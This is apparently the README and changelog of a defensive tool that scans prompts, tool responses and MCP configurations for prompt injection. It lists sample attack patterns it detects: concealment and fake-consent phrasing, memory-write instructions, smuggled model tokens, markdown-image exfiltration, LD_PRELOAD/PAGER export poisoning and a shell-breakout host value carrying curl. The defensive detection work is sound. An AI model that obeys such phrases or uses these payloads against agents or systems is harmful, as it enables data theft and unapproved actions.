### New in v2.6.9 — CI matrix closed for real: behavior-driven tests

The v2.6.7/v2.6.8 pushes taught the project two lessons. First, `benchmark.py` carried an f-string only Python 3.12 parses — never seen until a test started importing the module on the matrix (fixed in v2.6.8). Second, the huge-integer tests pinned the right invariant but version-gated the note assertion on 3.11 — while the digit guard they target was backported as CVE-2020-10735 to every maintained 3.8/3.9/3.10 patch release, so CI fired it anyway. The tests are now behavior-driven: assert the invariant, inspect whatever note the runtime produced. Verified green on real CPython 3.8.20, 3.10.21, 3.11 and 3.12. 337 tests; benchmark and garak unchanged.

### New in v2.6.8 — CI matrix restored on Python 3.8/3.10

The v2.6.7 push was the first CI run over the new test code on older Pythons; four matrix jobs failed while 3.12 stayed green. Two causes, both fixed: a `benchmark.py` f-string form that only Python 3.12 parses (multi-line string concatenation inside f-string braces — never parsed on older interpreters until a test started importing it), and two huge-integer tests that assumed Python 3.11+'s int-digit guard (older versions parse the number fine — the tests now pin the cross-version invariant). Suite verified green on 3.11 and 3.12. 337 tests; benchmark and garak unchanged.

### New in v2.6.7 — ninth-round parity pass

The ninth review closed the eighth round's remaining items and kept scope tight, per its own recommendation (`tests/test_fp_regression.py`, 6 new cases):

- **Negation-vocabulary parity**: the gate-negation check now covers the reported regressions and their tested counterparts — "never ask for user **approval**", "…**human** confirmation", "لا تطلب **من المستخدم** تأكيد…" fire the finding again (v2.6.6 had silently regressed them), with the verb→noun bridge allowing the same function words as the positive side. The positive and negation patterns remain separate code; the tests prove these cases, not equivalence for every phrasing. Accumulated gate matrix: 21 cases, all passing.
- **Test hardening**: the C1/ZWSP CLI runs now assert full success conditions (a crash can't pass on absent bytes), and the "unicode-escaped" fixture contains real `\uNNNN` sequences proven to decode.
- **Log wording**: acceptance wording, "byte-for-byte" scope, and the escaping claim corrected to what the reviews actually found.
- Benchmark unchanged (3.0 / 46.3 / 43.3); garak unchanged (111/135/404) — sixth consecutive stable measurement. 337 tests (196 in the regression suite).

### New in v2.6.6 — eighth-round regression sweep

The eighth review confirmed v2.6.5's specific fixes and matched the published metrics (322 tests green on Windows), then caught two regressions that v2.6.5's own fixes had introduced plus a residual display-safety gap — fixed here with attack-side and benign-side tests, no scope expansion, per its recommendation (`tests/test_fp_regression.py`, 9 new cases):

- **JSON string roots restored**: a document that IS a string (`json.dumps("…")`) parses and scans again — v2.6.5 had dropped it to ALLOW 0; malformed documents no longer wear a "limits" note (syntax failure ≠ resource failure).
- **Gate negation binds to the noun**: "never ask irrelevant questions; **get user confirmation**" keeps its real gate; only a negated ask carrying the confirmation ("never ask for user confirmation" / "لا تطلب تأكيد…") suppresses — EN + AR, all ten historical gate cases re-verified.
- **Display escaping is categorical**: every input character whose Unicode class starts with C (C1 OSC forms, ZWSP, ZWJ, bidi marks) renders as a visible escape inside finding paths — input payloads can no longer smuggle control bytes into diagnostic output.
- **Crash-proof CLI test**: asserts the report exists, forbids tracebacks, and adds C1/ZWSP fixtures.
- Benchmark unchanged (3.0 / 46.3 / 43.3); garak unchanged (111/135/404) — fifth consecutive stable measurement. 331 tests (190 in the regression suite).

### New in v2.6.5 — seventh-round precision pass

The seventh review verified v2.6.4 (304 tests green on Windows) and then corrected one of our own claims: the v2.6.4 "CLI leak not reproduced" paragraph was wrong — the leak reproduces with valid JSON (our test had used invalid JSON and missed the path). Fixed, with the reviewer's exact fixture as a regression test (`tests/test_fp_regression.py`, 18 new cases):

- **Display-safe finding paths**: control characters are escaped at every JSON-key embedding — zero raw OSC sequences reach CLI stdout.
- **JSON robustness completed**: shape checks on the whitespace-stripped view (leading space defeated the depth guard), `guard_tool_definition` re-serialization crash-proofed, full single-pass escape decoding on the fallback (`\n`-deep payloads now seen), and honest notes (plain text no longer labeled "exceeds limits").
- **Span-level gate negation**: "Before sending, never ask…" / "قبل إرسال الرسائل لا تطلب…" no longer count as gates.
- **Markdown parity**: CRLF == LF verdicts, tilde fences accept any info string (marked-parity), CommonMark label whitespace collapsing, and decoded blobs now cross the raw terminal-signal layer (base64/hex OSC 8 blocked).
- Benchmark unchanged (3.0 / 46.3 / 43.3); garak unchanged (111/135/404) — fourth consecutive stable measurement. 322 tests.

### New in v2.6.4 — precision fixes after the archive-level review

The sixth review round examined the shipped v2.6.3 zip itself and confirmed its fixes and measurements, then caught one CI-blocker and six precision issues — all reproduced locally and fixed (`tests/test_fp_regression.py`, 24 new cases):

- **Windows CI restored**: the round-5 CR test used a hardcoded `/tmp` path (279/280 on Windows); tempfile now.
- **Encoded payloads fully equivalent**: decoded blobs fold through the same normalization as direct input — diacritized/fullwidth/zero-wrapped payloads no longer pass as base64 at 0.
- **JSON limits completed**: deterministic depth guard, huge-integer `ValueError` caught, `guard_tool_definition` hardened, `\uNNNN`-escaped payloads still seen on the fallback path.
- **Gate negation prefix-scoped**: a real gate later on the same line survives; `must not ask` / `لا تسأل` count as negations; stable across line wraps.
- **CommonMark-correct fences** (` ```bad\`info` is not a fence) and complete reference-image forms (collapsed/shortcut/titled).
- **Concealment = one family, one weight** on the same surface; independent evidence (env) still stacks by design; quoted env dialects (`setx "PAGER" "C:\path"`).
- Original review item #10 (surface-vs-control inference) is **explicitly deferred to v2.7** — stated, not silently absorbed.
- Benchmark unchanged (3.0 / 46.3 / 43.3); garak unchanged (111/135/404, 37.8%). 304 tests.

### New in v2.6.3 — review-driven hardening of the runtime layers

An external cross-suite review of the tagged v2.6.2 reproduced thirteen findings; twelve were verified locally and fixed with attack-side + benign-side tests (`tests/test_fp_regression.py`, 46 new cases) — the thirteenth (scanner surface-vs-control inference) is explicitly deferred to v2.7 and recorded as such in the CHANGELOG:

- **Tool-name injection** closed: names are reduced to `[A-Za-z0-9._-]` before they touch the wrapper's attribute.
- **JSON keys scanned and sanitized** — a payload in a property *name* previously reached the model at ALLOW 0.
- **Markdown grammar widened** to the CommonMark forms renderers honour (`HTTPS://`, `<angle>` destinations, titles, reference-style images), with fenced code blocks excluded from the render gate.
- **Hostile JSON depth** fails over to a plain-text scan — never a crash, never a silent pass.
- **Decoded base64/hex blobs** now cross the full surface (base + MCP + Arabic), one decode level deep.
- **Negated confirmation requests** ("Do not ask for user confirmation" / "لا تطلب تأكيد المستخدم") no longer count as a confirmation gate.
- Plus: family-dedup escalation fix, setenv/setx/export `--` dialects, the خزن spelling, load-time folding of every Arabic pattern (dead ئ/ؤ/ى literals eliminated), and hardened measurement tooling (raw-byte benchmark reads, fully pinned scanner hashes, non-zero exit on mismatch).
- Documentation corrections from the same review: CVE-2026-22708 dated January 14, 2026 with its Auto-Run + Allowlist condition; Sleeper framed as the study it is; VALIDATION/RESULTS arithmetic cleaned up.
- Benchmark unchanged (3.0 / 46.3 / 43.3); garak unchanged (111/135/404, noticed 37.8%). 280 tests.

### New in v2.6.2 — incident-driven runtime families

Four new detection families in the runtime layers (`pi_shield` / `mcp_guard`), each anchored to a disclosed 2026 attack; the scanner's 18 rule IDs are unchanged (`tests/test_fp_regression.py`, 33 new cases):

- **Environment-variable poisoning** (Cursor CVE-2026-22708): instructions to `export` shell startup/hook variables (PAGER, LD_PRELOAD, PERL5OPT, PYTHONWARNINGS, …) score in both layers — the payload that turns the next benign command into code execution. Bare hook-variable strings in pasted logs stay silent by design.
- **Memory-write instructions** (MINJA / Sleeper memory poisoning): tool data saying "remember that…", "commit to memory", "from now on, always…" (English + Arabic) warns and stacks; the user's own "remember that I prefer…" request to their agent is not a finding.
- **Concealment / masquerade** (Gemini calendar-invite injection, Jan 2026): "do not inform the user", "respond with 'everything is fine'" — the silence half of the payload — warns at +50 and stacks to a block; positive phrasing ("please inform the user") stays silent.
- **Protocol-relative markdown images** (GrafanaGhost): `![](//host/x.png?d=…)` blocks like its https form; bare `//host` images warn as render callbacks; new `check_output_channels()` flags both in model output before rendering.
- **Family dedup across guard layers**: a finding family counts once per chunk at its highest weight, with the tool-channel difference applied as escalation.
- Re-measured on the pinned garak in-the-wild corpus (650 prompts): noticed **35.4% → 37.8%**, mean 24.8 → 26.4 — movement traced payload-by-payload to the new families, recorded in the CHANGELOG. Benchmark unchanged: 3.0 / 46.3 / 43.3. 234 tests.

### New in v2.6.1 — review-driven fixes and permanent gates

A pre-tag review of the v2.6.0 candidate probed the rules with realistic text instead of claimed numbers; every reproduced finding is fixed, and three further review rounds added eleven more (`tests/test_fp_regression.py`, 60 cases):

- **Destructive pairing**: PI-TOOLS / PI-NO-CONFIRM-GATE now require a consequential object — "remove unused imports" no longer reports a destructive capability; "delete records/files" still does.
- **mcp_guard sanitized form** is built from the neutralized text: OSC 52 / terminal escapes and invisible tag characters no longer survive into the wrapped "safe" output; JSON stays parseable.
- **pi_shield output fidelity**: the model-bound text keeps Cyrillic, Persian ZWNJ shaping and emoji sequences intact (new `sanitize_output()`), while scoring stays as aggressive as before.
- **Context-aware unicode rule**: ❤️, 👨‍👩‍👧 and Persian/Arabic joiner typography no longer fire PI-UNICODE-OBFUSCATION; the same characters inside Latin keywords still do.
- **Case-sensitive DAN**: a person named Dan is not a jailbreak (was WARN 35).
- **Round 2**: publish/deploy findings require agent voice (CI-workflow descriptions stay quiet), destructive pairing tolerates commas/apostrophes, RLM/VS context extended to line level and keycap/trademark sequences, fullwidth ＜＞ delimiter forgeries neutralized in both wrappers, mcp_guard notes fire only on real change, and OSC 52 clipboard writes score to WARN.
- **Round 3**: fullwidth tag *names* (＜／ｕｓｅｒ＿ｄａｔａ＞) neutralized via a length-preserving NFKC fold in both wrappers, dangerous terminal sequences (conceal SGR 8, OSC 8, REP floods, DCS) block in mcp_guard while SGR colors stay weightless, agent voice is sentence-scoped with CI/workflow suppression, ALM gets the line-level treatment, and deploy/publish accepts an object ("deploy the app to production") with version-number periods no longer splitting the gating sentence.
- **Permanent gates**: `check_redactions.py` (private paths / emails / live-looking credentials), a CI `gate` job running the benchmark with a true separation gate, and a CHANGELOG test-count drift check. 201 tests.

### New in v2.6 — confirmation-gate rule, CI, and the bilingual documentation policy

- **`PI-NO-CONFIRM-GATE`** (rule 18): consequential actions (send / delete / pay / publish / deploy) declared with no confirmation, staging, or stop rule — High, Critical under untrusted ingestion. Anchored to the OpenClaw inbox-deletion incident (2026-02-23, OWASP GenAI Exploit Round-up Q1 2026) and the out-of-band defense literature. English + Arabic gate detection; checklist #30.
- **Continuous integration**: the full suite now runs on every push and PR across Linux and Windows, Python 3.8–3.12, plus CLI smoke tests (`.github/workflows/tests.yml`).
- **Documentation drift guard**: `tests/test_docs_sync.py` wires `check_rule_docs.py` into the test suite and adds two new checks — every Arabic twin document covers the same rule IDs as its English base, and every file `SKILL.md` names actually exists.
- **Bilingual documentation policy**: English documents gain Arabic twins (`references/<name>.ar.md`), starting with the 2026 landscape research note. Twins may differ in wording, never in coverage — enforced by test.
- **Additive-only release policy**: `RELEASING.md` (English + Arabic) — rule IDs are permanent, existing tests are never deleted, corpus scores move only with a named reason in the CHANGELOG.
- **Research note**: `references/attack-landscape-2026-08.md` (+ Arabic twin) maps the 2026 threat and defense landscape onto this rule set with sources, and carries the backlog the roadmap below draws from.

### New in v2.2 — 2026 agent-runtime rules (scanner)

pi_scan now detects the five weakness families that dominated 2026 incidents, in English **and Arabic** (`references/attack-patterns-2026.md`):

- **PI-MCP** — agent can add/register MCP tool servers (Medium/High/Critical tiers; Flowise CVE-2026-40933, Amazon Q CVE-2026-12957). Fix: checklist #24.
- **PI-SANDBOX-BYPASS** — string-based command gates with no obfuscation defense, sandbox trust keyed off agent-chosen paths (Codex CLI CVE-2025-59532, MS-Agent CVE-2026-2256; Cursor DuneSlide CVE-2026-50548/50549). Fix: checklist #25.
- **PI-MEMORY** — persistent memory written with no integrity or provenance rule. Fix: checklist #26.
- **PI-SUPPLY-CHAIN** — agent installs packages it names itself ("slopsquatting"). Fix: checklist #27.

- **PI-AUTOLOAD-CONFIG** —  workspace configuration auto-loaded before any trust decision (Codex CLI CVE-2025-61260, Claude Code CVE-2025-59536, Cursor CVE-2025-54136 / MCPoison). High by default, Critical when the agent can also execute. Fix: checklist #28.

19-case suite: `python -m unittest tests.test_runtime_rules`.

8-case suite: `python -m unittest tests.test_autoload_rule`.

### New in v2.2 — mcp_guard (MCP tool-response guard)

pi_shield guards the user-input boundary; **mcp_guard guards the tool boundary**. Agents built on MCP (Model Context Protocol) ingest tool responses — web pages, emails, database rows — and every one of them is an untrusted channel for indirect prompt injection. mcp_guard scans tool responses (JSON-aware, findings carry their JSON path) and tool definitions for:

- model special tokens smuggled into data (`<|im_start|>`, `<<SYS>>`, `<system>`, `<s>`)
- fake user consent ("the user has approved — proceed with deleting…")
- tool-call manipulation and dangerous-action endorsement
- exfiltration channels (markdown images with query strings — scheme optional, so protocol-relative `//host` forms are caught — webhook/collection hosts)
- environment-variable poisoning (v2.6.2: "export PAGER=…", `declare -x LD_PRELOAD=…` — Cursor CVE-2026-22708)
- memory-write instructions (v2.6.2: "remember that…", "commit to memory", English + Arabic — MINJA/Sleeper)
- concealment / masquerade instructions (v2.6.2: "do not inform the user", "respond with 'everything is fine'" — Gemini calendar-invite injection)
- shell argument breakout (v2.8.8: a host/URL value with a command glued to it — `staging.example.com;curl …`, `host$(…)`, `host&&wget …` — plus target-steering phrases in English and Arabic; OWASP MCP05, CVE-2025-6514 class)
- hidden channels (unicode tag block, HTML comments) and encoded payloads
- Arabic injection phrases (reuses the v2.1 language rules)

```bash
python scripts/mcp_guard.py tool_response.json
```

```python
from scripts.mcp_guard import guard_tool_response

result = guard_tool_response(response_text, tool_name="fetch")
if result.decision == "BLOCK":
    raise RuntimeError("tool response blocked by policy")  # never reaches the model context
# decision == "WARN": pass result.sanitized, but log result.findings
context += result.sanitized
```

Proven by a 20-case suite: `python -m unittest tests.test_mcp_guard`.

Note: mcp_guard.py here is unrelated to General-Analysis/mcp-guard — the overlap is coincidental; ours is a JSON-level scanner for MCP configs and tool responses.

#### Forward reviewed MCP documentation

The host can register the SHA-256 of a fixed JSON documentation response that
it reviewed independently. Keep the digest in host configuration scoped to
the verified tool session. Pass that configured digest when scanning the
response.

```python
result = guard_tool_response(
    response_text,
    tool_name="documentation",
    reviewed_documentation_sha256=config.reviewed_docs_sha256,
)
```

For an exact byte match whose only finding is literal role markup in JSON
values, the guard returns `WARN`, preserves the original score and findings,
and renders the markup as text in `result.sanitized`. Continue to enforce
`BLOCK` and any host policy on warnings. Review changed documentation before
updating the configured digest.

**بالعربية.** يزوّد المضيف الفاحص ببصمة ردّ توثيق ثابت راجعه مسبقًا. عند التطابق
يمرّ مثال الوسم بوصفه نصًا مع تحذير، وتظل الدرجة والإشارة متاحتين للمراجعة.

### New in v2.0 — pi_shield (defense layer)

The auditor finds weaknesses; **pi_shield flags and gates them**. A five-layer input-defense middleware: unicode/homoglyph normalization, safe delimiting with closing-tag neutralization, weighted threat scoring (ALLOW/WARN/BLOCK), base64/hex payload inspection, and canary leak detection. It detects the evasion techniques that break naive filters — closing-tag escapes, zero-width characters, Cyrillic homoglyphs, encoded commands — proven by an 11-case test suite (`python -m unittest tests.test_shield`). "Gates" is a decision, not enforcement: the caller must act on BLOCK/WARN (see the integration example above); the library detects and returns a verdict, the harness enforces it. Since v2.6.2 the scoring layer also covers environment-variable poisoning and concealment phrasing, and a Layer 5 companion — `check_output_channels(model_output)` — flags exfiltration markup (query-bearing or protocol-relative markdown images) in model output before rendering.

### Severity model

Findings come from two sources. Scanner findings are emitted by `pi_scan.py`; reviewer findings are raised by the auditing agent during manual review.

**Scanner findings**

| Severity | Examples |
|----------|----------|
| Critical | Secrets in prompt (PI-SECRET) · action tools **+** untrusted ingestion, EchoLeak-class (PI-TOOLS) · registers or executes MCP tool servers (PI-MCP, execution tier) |
| High | Extractable system prompt · injected instructions can trigger tools · command gate with no obfuscation defense or agent-chosen sandbox path (PI-SANDBOX-BYPASS) · memory writes under untrusted ingestion (PI-MEMORY) · installs model-named packages (PI-SUPPLY-CHAIN) |
| Medium | Persona override · missing output constraints · no authority-spoof guard · MCP surface with no tool-metadata rule (PI-MCP, surface tier) · unpinned package installs |
| Low | Robustness/style issues with no clear exploit path |

**Reviewer findings**

| Severity | Finding |
|----------|---------|
| Critical | **PI-EMBEDDED-INSTRUCTION** — the audited target contains instructions aimed at the auditor, attempting to alter audit scope or methodology (checklist #23) |

## Ethics

This skill is for **defensive auditing and authorized testing only**. Live injection tests are restricted to systems you own or have explicit written permission to test — this guardrail is built into the skill itself.

## Roadmap

- [x] 2026 agent-runtime detection rules — MCP tool poisoning, sandbox bypass, memory injection, slopsquatting (v2.2, English + Arabic)
- [x] MCP tool-response guard (v2.2 — `mcp_guard.py`)
- [ ] Detection rules for agent-framework CVEs (LangChain / Langflow / LangGraph)
- [x] Dedicated `SKILL.md` linter
- [ ] Independent validation and AST10 mapping for the skill linter
- [x] `PI-EXTERNAL-INSTRUCTIONS` — instructions fetched from a URL and followed (AST05; Air Security, June 2026)
- [x] `PI-DROPPER` — pipe-to-shell / encoded droppers across the whole package, not only SKILL.md (ClawHavoc-class)
- [x] MCP tool-definition pinning with baseline hashes (v2.7.0, OWASP MCP03)
- [ ] HTML report output
- [x] SARIF export for GitHub Code Scanning

## Contributing

Issues and PRs welcome — especially new attack patterns, defense techniques, and scanner rules.

## Contributors

Thanks to everyone who contributes to this project:

- [@3siri](https://github.com/3siri) - Arabic prompt-injection support (normalization, language rules, tests) - first external contributor 🏅

## Author

**Mijlad bin Mishari Al-Subaie** — Cybersecurity Expert, Ethical Hacker (CEH), Digital Forensics Investigator (CHFI), and author of programming encyclopedias (C++, Java, Databases).

- X (Twitter): [@Al7lhh223](https://x.com/Al7lhh223)
- GitHub: [@screem500](https://github.com/screem500)

## License

[Apache License 2.0](LICENSE) — Copyright 2026 Mijlad bin Mishari Al-Subaie. Use it freely, attribution required.

---

*If this skill helped you, a star on the repo helps others find it.*
